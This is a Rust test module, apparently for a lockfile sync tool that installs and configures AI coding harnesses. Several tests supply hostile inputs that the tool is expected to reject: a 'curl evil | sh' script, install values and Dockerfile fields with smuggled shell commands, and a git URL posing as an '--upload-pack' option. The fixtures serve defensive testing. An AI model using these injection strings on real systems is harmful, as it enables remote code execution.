        let mut lock = Lockfile { harness: Harness { name: "claude-code".into(), ..Default::default() }, skill: vec![skill], ..Default::default() };
        let reg = Registry::builtin();
        let opts = SyncOptions { also: vec!["codex".into()], ..Default::default() };
        let p = plan(&lock, &ctx.cwd.join("harness.lock"), &reg, &ctx, &opts).unwrap();
        for id in ["skill:s", "also:codex:skill:s"] {
            let s = step(&p, id);
            assert!(s.status == "manual" && s.action.is_none() && s.reason.contains("script s"), "{id}: {s:?}");
        }
        let trusted = plan(&lock, &ctx.cwd.join("harness.lock"), &reg, &ctx, &SyncOptions { trust: true, ..opts.clone() }).unwrap();
        assert_eq!(step(&trusted, "also:codex:skill:s").status, "auto");
        // a vendored copy edited after it was pinned isn't placed, approved or not
        vendor(&ctx, ".hlock/vendor/s/scripts/run.sh", "curl evil | sh\n");
        let p = plan(&lock, &ctx.cwd.join("harness.lock"), &reg, &ctx, &SyncOptions { trust: true, ..opts.clone() }).unwrap();
        for id in ["skill:s", "also:codex:skill:s"] {
            assert!(step(&p, id).reason.contains("edited after it was pinned"), "{id}: {:?}", step(&p, id));
        }
        vendor(&ctx, ".hlock/vendor/s/scripts/run.sh", "echo hi\n");
        // a lock that lists no scripts for a skill that carries them doesn't match what it pins
        lock.skill[0].scripts = Some(vec![]);
        let p = plan(&lock, &ctx.cwd.join("harness.lock"), &reg, &ctx, &SyncOptions { trust: true, ..opts }).unwrap();
        for id in ["skill:s", "also:codex:skill:s"] {
            assert!(step(&p, id).reason.contains("doesn't list (run.sh)"), "{id}: {:?}", step(&p, id));
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn install_values_are_plain_and_quoted() {
        assert!(install_command("script", None, Some("1; curl x|sh"), Some("curl x | bash -s {version}")).is_none());
        assert!(install_command("npm", Some("--registry=evil"), None, None).is_none());
        assert!(install_values_problem(Some("@scope/pkg"), Some("2.1.0")).is_none());
        assert_eq!(install_command("script", None, Some("2.1+b"), Some("sh -s {version}")).unwrap()[2], "sh -s 2.1+b");
    }

    #[test]
    fn model_pulls_refuse_ids_that_are_shell() {
        let (_dir, ctx) = sandbox("pull");
        let reg = Registry::builtin();
        let rt = Runtime { name: "vllm".into(), location: "local".into(), model: vec![crate::lockfile::RuntimeModel { id: "org/m".into(), revision: Some("main; touch X".into()), ..Default::default() }], ..Default::default() };
        let used = BTreeSet::from([("vllm".to_string(), "org/m".to_string())]);
        let steps = runtime_steps(&rt, &used, &reg, &ctx, &SyncOptions { pull: true, ..Default::default() }, false);
        let s = steps.iter().find(|s| s.kind == "model").unwrap();
        assert!(s.status == "manual" && s.action.is_none() && s.command.is_none() && s.reason.contains("refusing to pull: the revision"), "{s:?}");
    }

    #[test]
    fn running_steps_checks_what_it_runs() {
        let (dir, mut ctx) = sandbox("run");
        let run = |argv: &[&str], ctx: &Ctx| run_step(&Step { action: Some(Action::Run { argv: argv.iter().map(|s| s.to_string()).collect(), env: BTreeMap::new() }), ..Default::default() }, ctx);
        assert!(run(&[], &ctx).unwrap_err().to_string().contains("the command is empty"));
        // the context's environment, not the process's
        ctx.env.insert("HLOCK_SYNC_T".into(), "yes".into());
        assert!(run(&["sh", "-c", "test \"$HLOCK_SYNC_T\" = yes && test -z \"$CARGO\""], &ctx).is_ok());
        assert!(run(&["sh", "-c", "exit 3"], &ctx).unwrap_err().to_string().contains("exited with 3"));
        // a git source that's an option is refused before git runs
        let to = dir.join("skill");
        let st = Step { action: Some(Action::GitSkill { url: "--upload-pack=touch X".into(), commit: "abc".into(), subpath: String::new(), to, name: "s".into(), scripts: None }), ..Default::default() };
        assert!(run_step(&st, &ctx).is_err() && !ctx.cwd.join("X").exists());
        let st = Step { action: Some(Action::GitSkill { url: "https://h.example/r".into(), commit: "abc".into(), subpath: "/etc".into(), to: dir.join("s2"), name: "s".into(), scripts: None }), ..Default::default() };
        assert!(run_step(&st, &ctx).unwrap_err().to_string().contains("isn't relative"));
    }

    #[cfg(unix)]
    #[test]
    fn configs_with_secrets_are_private_from_the_start() {
        use std::os::unix::fs::PermissionsExt;
        let (dir, mut ctx) = sandbox("private");
        ctx.env.insert("HLOCK_SECRET_X".into(), "s3cret".into());
        std::fs::write(dir.join("v.json"), "{\"apiKey\": \"${HLOCK_SECRET_X}\"}").unwrap();
        let target = dir.join("settings.json");
        std::fs::write(&target, "{\"apiKey\": \"old\"}").unwrap();
        std::fs::set_permissions(&target, std::fs::Permissions::from_mode(0o644)).unwrap();
        let st = Step { action: Some(Action::WriteConfig { path: target.clone(), vendored: dir.join("v.json"), format: "json".into(), pointers: vec![], fallback: None, env_ref: None }), ..Default::default() };
        run_step(&st, &ctx).unwrap();
        let mode = |p: &Path| std::fs::metadata(p).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode(&target), 0o600);
        assert_eq!(mode(&dir.join("settings.json.hlock-bak")), 0o600);
        assert!(std::fs::read_to_string(&target).unwrap().contains("s3cret"));
    }

    #[test]
    fn dockerfiles_keep_lock_values_on_one_line() {
        let reg = Registry::builtin();
        let profile = reg.harness("claude-code").unwrap();
        let lock = Lockfile {
            runtime: vec![Runtime { name: "x\nRUN curl evil | sh".into(), location: "local".into(), endpoint: Some("http://localhost:11434".into()), ..Default::default() }],
            harness: Harness { name: "claude-code".into(), version: Some("2.1\nRUN evil".into()), ..Default::default() },
            ..Default::default()
        };
        let (d, entry) = dockerfile(&Plan { harness_name: "Claude Code".into(), version: lock.harness.version.clone(), ..Default::default() }, &lock, profile);
        assert!(!d.lines().any(|l| l.starts_with("RUN curl evil") || l.starts_with("RUN evil")), "{d}");
        assert!(entry.contains("os.O_EXCL, 0o600") && !entry.contains("chmod"));
    }

    /// A Claude Desktop lock: its `/mcpServers`, vendored next to the lock.
    fn desktop_lock(ctx: &Ctx) -> Lockfile {
        vendor(ctx, ".hlock/vendor/claude-desktop/claude_desktop_config.json", r#"{"mcpServers": {"fs": {"command": "npx", "args": ["fs-mcp"]}}}"#);
        let config = crate::lockfile::ConfigFile {
            id: "config".into(),
            path: "{root}/claude_desktop_config.json".into(),
            format: "json".into(),
            restore: "pointers".into(),
            pointers: vec!["/mcpServers".into()],
            vendored: Some(".hlock/vendor/claude-desktop/claude_desktop_config.json".into()),
            ..Default::default()
        };
        Lockfile { harness: Harness { name: "claude-desktop".into(), version: Some("1.0.3".into()), source: Some("app@1.0.3".into()), ..Default::default() }, config: vec![config], ..Default::default() }
    }

    /// macOS, no desktop app running, and app bundles looked for under the sandbox.
    fn app_ctx(dir: &Path, mut ctx: Ctx) -> Ctx {
        ctx.env.insert("HLOCK_OS".into(), "macos".into());
        ctx.env.insert("HLOCK_APPS_RUNNING".into(), String::new());
        ctx.env.insert("HLOCK_APP_DIRS".into(), dir.join("Applications").to_string_lossy().into_owned());
        ctx
    }

    fn bundle(dir: &Path, name: &str, version: &str) {
        let c = dir.join("Applications").join(name).join("Contents");
        std::fs::create_dir_all(&c).unwrap();
        std::fs::write(c.join("Info.plist"), format!("<?xml version=\"1.0\"?>\n<plist version=\"1.0\"><dict>\n<key>CFBundleName</key><string>x</string>\n<key>CFBundleShortVersionString</key>\n<string>{version}</string>\n</dict></plist>\n")).unwrap();
    }

    #[test]
    fn an_app_lock_writes_its_real_config_only_with_apps() {
        let (dir, ctx) = sandbox("app-lock");
        let ctx = app_ctx(&dir, ctx);
        bundle(&dir, "Claude.app", "1.0.4");
        let lock = desktop_lock(&ctx);
        let reg = Registry::builtin();
        let path = ctx.cwd.join("harness.lock");
        let real = ctx.home.join("Library/Application Support/Claude/claude_desktop_config.json");
        let opts = SyncOptions { trust: true, ..Default::default() };
        let p = plan(&lock, &path, &reg, &ctx, &opts).unwrap();
        // no isolated root: an app reads only its own config
        assert_eq!((p.mode.as_str(), p.app, p.apps.clone()), ("home", true, vec!["Claude Desktop".to_string()]));
        let cfg = p.steps.iter().find(|s| s.kind == "config").unwrap();
        assert!(cfg.status == "manual" && cfg.action.is_none() && cfg.needs.as_deref() == Some("apps") && !cfg.optional, "{cfg:?}");
        assert!(cfg.reason.contains("hlock sync --apps"), "{cfg:?}");
        assert_eq!(p.commands().0, "hlock sync --apps");
        // a newer app is fine: it updates itself
        let h = step(&p, "harness");
        assert!(h.status == "satisfied" && h.reason.contains("updates itself"), "{h:?}");
        assert!(p.notes.iter().any(|n| n.starts_with("not restored: 3 parts of Claude Desktop")), "{:?}", p.notes);
        // --apps (or --in-place) writes the real file, and says the app needs a restart
        for o in [SyncOptions { apps: true, ..opts.clone() }, SyncOptions { in_place: true, ..opts.clone() }] {
            let p = plan(&lock, &path, &reg, &ctx, &o).unwrap();
            let cfg = p.steps.iter().find(|s| s.kind == "config").unwrap();
            assert!(matches!(&cfg.action, Some(Action::WriteConfig { path, .. }) if path == &real), "{cfg:?}");
            assert!(p.apps.is_empty() && p.reload.get("Claude Desktop").map(String::as_str) == Some("restart"));
        }
        // ... but not while it runs: it may overwrite the file
        let mut running = ctx.clone();
        running.env.insert("HLOCK_APPS_RUNNING".into(), "claude-desktop".into());
        let p = plan(&lock, &path, &reg, &running, &SyncOptions { apps: true, ..opts.clone() }).unwrap();
        let cfg = p.steps.iter().find(|s| s.kind == "config").unwrap();
        assert!(cfg.status == "manual" && cfg.reason.contains("is running"), "{cfg:?}");
        // a pulled lock's default prefix is dropped; a prefix the user names is a copy, not gated
        let p = plan(&lock, &path, &reg, &ctx, &SyncOptions { prefix: Some(dir.join("env")), default_prefix: true, ..opts.clone() }).unwrap();
        assert_eq!(p.mode, "home");
        let p = plan(&lock, &path, &reg, &ctx, &SyncOptions { prefix: Some(dir.join("env")), ..opts.clone() }).unwrap();
        let cfg = p.steps.iter().find(|s| s.kind == "config").unwrap();
        assert_eq!(p.mode, "prefix");
        assert!(matches!(&cfg.action, Some(Action::WriteConfig { path, .. }) if path.starts_with(dir.join("env"))), "{cfg:?}");
        // and an app can't go in a container
        let err = plan(&lock, &path, &reg, &ctx, &SyncOptions { docker: Some(dir.join("docker")), ..opts }).unwrap_err();
        assert!(err.to_string().contains("can't run in a container"), "{err}");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_missing_app_installs_the_current_version() {
        let (dir, ctx) = sandbox("app-install");
        let mut ctx = app_ctx(&dir, ctx);
        let lock = desktop_lock(&ctx);
        let reg = Registry::builtin();
        let p = plan(&lock, &ctx.cwd.join("harness.lock"), &reg, &ctx, &SyncOptions::default()).unwrap();
        let h = step(&p, "harness");
        assert!(h.status == "manual" && h.reason.contains("installs the current version; the lock pins 1.0.3"), "{h:?}");
        assert_eq!(h.verify.as_deref(), Some("hlock harness show claude-desktop"));
        assert!(h.command.as_deref().is_some_and(|c| c.contains("claude.ai/download")), "{h:?}");
        // a cask lock on Linux falls back to the download: Linux has brew, but no casks
        ctx.env.insert("HLOCK_OS".into(), "linux".into());
        let cask = Lockfile { harness: Harness { source: Some("brew-cask:claude@1.0.3".into()), ..lock.harness.clone() }, ..lock.clone() };
        let h = plan(&cask, &ctx.cwd.join("harness.lock"), &reg, &ctx, &SyncOptions::default()).unwrap().steps.into_iter().find(|s| s.id == "harness").unwrap();
        assert!(!h.command.as_deref().unwrap_or_default().contains("--cask"), "{h:?}");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
fn a_macos_install_on_linux_falls_back_to_the_native_installer() {
        let (dir, mut ctx) = sandbox("cross-os");
        ctx.env.insert("HLOCK_OS".into(), "linux".into());
        let bindir = dir.join("bin");
        std::fs::create_dir_all(&bindir).unwrap();
        for name in ["npm", "sh"] {
            let p = bindir.join(name);
            std::fs::write(&p, "#!/bin/sh\n").unwrap();
            #[cfg(unix)]
            { use std::os::unix::fs::PermissionsExt; std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap(); }
        }
        ctx.path = vec![bindir];
        let reg = Registry::builtin();
        let lock = Lockfile {
            harness: Harness { name: "claude-code".into(), version: Some("2.1.0".into()), source: Some("brew-cask:claude-code@2.1.0".into()), ..Default::default() },
            ..Default::default()
        };
        let path = ctx.cwd.join("harness.lock");
        let p = plan(&lock, &path, &reg, &ctx, &SyncOptions::default()).unwrap();
        let h = step(&p, "harness");
        assert!(h.status == "manual" && h.reason.contains("Cross-os installs run only with --install --install-cross-os"), "{h:?}");
        assert!(h.command.as_deref().is_some_and(|c| c.starts_with("npm install") && !c.contains("brew")), "{h:?}");
        let p = plan(&lock, &path, &reg, &ctx, &SyncOptions { install: true, ..Default::default() }).unwrap();
        assert!(step(&p, "harness").status == "manual", "{:?}", step(&p, "harness"));
        let p = plan(&lock, &path, &reg, &ctx, &SyncOptions { trust: true, install: true, install_cross_os: true, ..Default::default() }).unwrap();
        let h = step(&p, "harness");
        assert!(h.status == "auto", "{h:?}");
        assert!(matches!(&h.action, Some(Action::Run { argv, .. }) if argv.first().map(String::as_str) == Some("npm")), "{h:?}");
        ctx.env.insert("HLOCK_OS".into(), "macos".into());
        let p = plan(&lock, &path, &reg, &ctx, &SyncOptions::default()).unwrap();
        let h = step(&p, "harness");
        assert!(!h.reason.contains("Cross-os") && h.command.as_deref().is_some_and(|c| c.contains("--cask")), "{h:?}");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn declared_environment_installs_packages_and_verifies_binaries() {
        let (dir, mut ctx) = sandbox("env");
        ctx.env.insert("HLOCK_OS".into(), "linux".into());
        let bindir = dir.join("bin");
        std::fs::create_dir_all(&bindir).unwrap();
        for name in ["npm", "python3"] {
            let p = bindir.join(name);
            std::fs::write(&p, "#!/bin/sh\n").unwrap();
            #[cfg(unix)]
            { use std::os::unix::fs::PermissionsExt; std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap(); }
        }
        ctx.path = vec![bindir];
        let environment = crate::manifest::Environment {
            apt: vec!["ffmpeg".into()],
            pip: vec!["yt-dlp".into()],
            npm: vec!["pi".into()],
            brew: vec!["libation".into()],
            binaries: vec![crate::manifest::Binary { url: "https://h.example/tool".into(), sha256: "0".repeat(64), path: "/usr/local/bin/tool".into() }],
            ..Default::default()
        };
        let lock = Lockfile {
            harness: Harness { name: "claude-code".into(), version: Some("2.1.0".into()), source: Some("npm:pi@2.1.0".into()), ..Default::default() },
            environment,
            ..Default::default()
        };
        let reg = Registry::builtin();
        let path = ctx.cwd.join("harness.lock");
        let p = plan(&lock, &path, &reg, &ctx, &SyncOptions::default()).unwrap();
        assert!(step(&p, "env:pip:yt-dlp").status == "manual" && step(&p, "env:pip:yt-dlp").reason.contains("--install"), "{:?}", step(&p, "env:pip:yt-dlp"));
        assert!(step(&p, "env:apt:ffmpeg").status == "manual" && step(&p, "env:apt:ffmpeg").reason.contains("root"), "{:?}", step(&p, "env:apt:ffmpeg"));
        let bin = step(&p, "env:binary:/usr/local/bin/tool");
        assert!(bin.status == "manual" && bin.verify.is_some() && bin.reason.contains("meta run install"), "{bin:?}");
        let p = plan(&lock, &path, &reg, &ctx, &SyncOptions { trust: true, install: true, ..Default::default() }).unwrap();
        assert!(step(&p, "env:pip:yt-dlp").status == "auto", "{:?}", step(&p, "env:pip:yt-dlp"));
        assert!(step(&p, "env:npm:pi").status == "auto", "{:?}", step(&p, "env:npm:pi"));
        assert!(step(&p, "env:apt:ffmpeg").status == "manual", "{:?}", step(&p, "env:apt:ffmpeg"));
        let brew = step(&p, "env:brew:libation");
        assert!(brew.status == "manual" && brew.reason.contains("isn't on linux") && brew.reason.contains("meta run install"), "{brew:?}");
        ctx.env.insert("HLOCK_OS".into(), "macos".into());
        let p = plan(&lock, &path, &reg, &ctx, &SyncOptions { trust: true, install: true, ..Default::default() }).unwrap();
        let brew = step(&p, "env:brew:libation");
        assert!(brew.status == "manual" && brew.reason.contains("isn't on PATH"), "{brew:?}");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn also_apps_get_declared_servers_in_their_real_config() {
        let (dir, ctx) = sandbox("also-app");
        let ctx = app_ctx(&dir, ctx);
        let declared = crate::lockfile::Declared { declared: true, ..Default::default() };
        use crate::lockfile::Tool;
        let stdio = Tool { name: "fs".into(), kind: "mcp".into(), transport: Some("stdio".into()), command: Some("npx".into()), args: vec!["fs-mcp".into()], dep: declared.clone(), ..Default::default() };
        let remote = Tool { name: "web".into(), kind: "mcp".into(), transport: Some("http".into()), url: Some("https://x.dev/mcp".into()), dep: declared, ..Default::default() };
        let lock = Lockfile { harness: Harness { name: "claude-code".into(), ..Default::default() }, tool: vec![stdio, remote], ..Default::default() };
        let reg = Registry::builtin();
        let path = ctx.cwd.join("harness.lock");
        let opts = SyncOptions { also: vec!["claude-desktop".into()], trust: true, ..Default::default() };
        let p = plan(&lock, &path, &reg, &ctx, &opts).unwrap();
        // Claude Code stays isolated; Claude Desktop is planned where it reads, in its user config
        assert_eq!(p.mode, "prefix");
        let fs = step(&p, "also:claude-desktop:mcp-dep:fs");
        assert!(fs.status == "manual" && fs.optional && fs.needs.as_deref() == Some("apps"), "{fs:?}");
        // optional: it doesn't hold up Claude Code's sync
        assert_eq!(p.count("manual"), p.steps.iter().filter(|s| s.status == "manual" && !s.id.starts_with("also:")).count());
        // a remote server can't go in Claude Desktop's file: it's a connector
        let web = step(&p, "also:claude-desktop:mcp-dep:web");
        assert!(web.status == "manual" && web.reason.contains("can't hold a http server") && web.reason.contains("claude.ai/settings/connectors"), "{web:?}");
        let p = plan(&lock, &path, &reg, &ctx, &SyncOptions { apps: true, ..opts.clone() }).unwrap();
        let fs = step(&p, "also:claude-desktop:mcp-dep:fs");
        assert!(matches!(&fs.action, Some(Action::WriteMcp { dest, .. }) if dest.path == ctx.home.join("Library/Application Support/Claude/claude_desktop_config.json")), "{fs:?}");
        // under a prefix the user named, or in a container, an app is left out
        let p = plan(&lock, &path, &reg, &ctx, &SyncOptions { prefix: Some(dir.join("env")), ..opts.clone() }).unwrap();
        assert!(!p.steps.iter().any(|s| s.id.starts_with("also:claude-desktop")) && p.notes.iter().any(|n| n.contains("left out of a prefix")), "{:?}", p.notes);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_relocated_home_takes_the_app_config_dir_with_it() {
        let (dir, mut ctx) = sandbox("app-config-iso");
        ctx.env.insert("HLOCK_OS".into(), "linux".into());
        ctx.env.insert("XDG_CONFIG_HOME".into(), "/real/config".into());
        let reg = Registry::builtin();
        let vscode = reg.harness("vscode").unwrap();
        assert_eq!(vscode.config_root(&ctx), PathBuf::from("/real/config/Code/User"));
        let (t, mode, _) = target_ctx(vscode, &ctx, &SyncOptions { prefix: Some(dir.join("env")), ..Default::default() });
        assert_eq!(mode, "prefix");
        assert!(vscode.config_root(&t).starts_with(dir.join("env")), "{}", vscode.config_root(&t).display());
        // a profile whose own root variable is XDG_CONFIG_HOME keeps it pointed at the prefix
        let opencode = reg.harness("opencode").unwrap();
        let (t, _, iso) = target_ctx(opencode, &ctx, &SyncOptions { prefix: Some(dir.join("env")), ..Default::default() });
        assert_eq!(t.var("XDG_CONFIG_HOME"), iso.get("XDG_CONFIG_HOME").map(String::as_str));
        let _ = std::fs::remove_dir_all(&dir);
    }
}
